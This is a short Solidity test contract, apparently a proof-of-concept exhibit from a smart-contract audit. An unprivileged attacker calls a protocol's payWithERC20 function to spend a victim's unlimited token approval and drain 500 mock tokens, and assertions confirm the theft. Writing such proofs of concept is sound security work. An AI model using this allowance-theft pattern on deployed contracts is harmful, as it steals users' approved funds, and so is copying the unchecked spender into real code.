// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Normal setup: victim holds tokens and approves the protocol for fees.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unprivileged attacker directly invokes payWithERC20 to spend victim's approval.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(victim), victimBefore - 500e18, "victim was not drained");
        assertEq(mockToken.balanceOf(attacker), attackerBefore + 500e18, "attacker did not receive funds");
    }
}
